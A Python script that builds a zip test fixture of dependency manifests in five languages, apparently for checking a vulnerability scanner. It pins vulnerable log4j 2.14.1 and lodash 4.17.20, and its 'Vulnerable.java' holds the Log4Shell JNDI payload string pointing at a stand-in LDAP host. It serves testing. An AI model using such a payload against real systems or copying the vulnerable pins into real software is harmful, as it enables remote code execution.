from pathlib import Path
from zipfile import ZIP_DEFLATED, ZipFile

root = Path(__file__).resolve().parents[1]
runtime = root / ".runtime"
runtime.mkdir(exist_ok=True)
files = {
    "package.json": '{"name":"acceptance-five-languages","version":"1.0.0","dependencies":{"lodash":"^4.17.20"}}\n',
    "package-lock.json": '{"name":"acceptance-five-languages","version":"1.0.0","lockfileVersion":3,"packages":{"":{"name":"acceptance-five-languages","version":"1.0.0","dependencies":{"lodash":"^4.17.20"}},"node_modules/lodash":{"version":"4.17.20","license":"MIT"}}}\n',
    "pom.xml": '<project><modelVersion>4.0.0</modelVersion><groupId>demo</groupId><artifactId>acceptance</artifactId><version>1.0</version><properties><log4j.version>2.14.1</log4j.version></properties><dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>${log4j.version}</version></dependency></dependencies></project>\n',
    "requirements.txt": 'requests==2.31.0\nDjango>=4.2,<5\n',
    "composer.lock": '{"packages":[{"name":"monolog/monolog","version":"v2.9.0","license":["MIT"],"require":{}}]}\n',
    "composer.json": '{"require":{"monolog/monolog":"2.9.0"}}\n',
    "go.mod": 'module example.com/acceptance\n\ngo 1.23\n\nrequire github.com/pkg/errors v0.9.1\n',
    "src/main/java/demo/Vulnerable.java": 'package demo;\n\npublic class Vulnerable {\n    public static void main(String[] args) {\n        // Fixed local fixture: no network request is executed.\n        Object value = null;\n        JndiLookup.lookup("${jndi:ldap://example.invalid/a}");\n    }\n}\n',
    "src/main.js": 'const _ = require("lodash");\nconsole.log(_.get({ safe: true }, "safe"));\n',
}
archive = runtime / "five-language-fixture.zip"
with ZipFile(archive, "w", ZIP_DEFLATED) as output:
    for name, content in files.items():
        output.writestr(name, content)
print(archive)
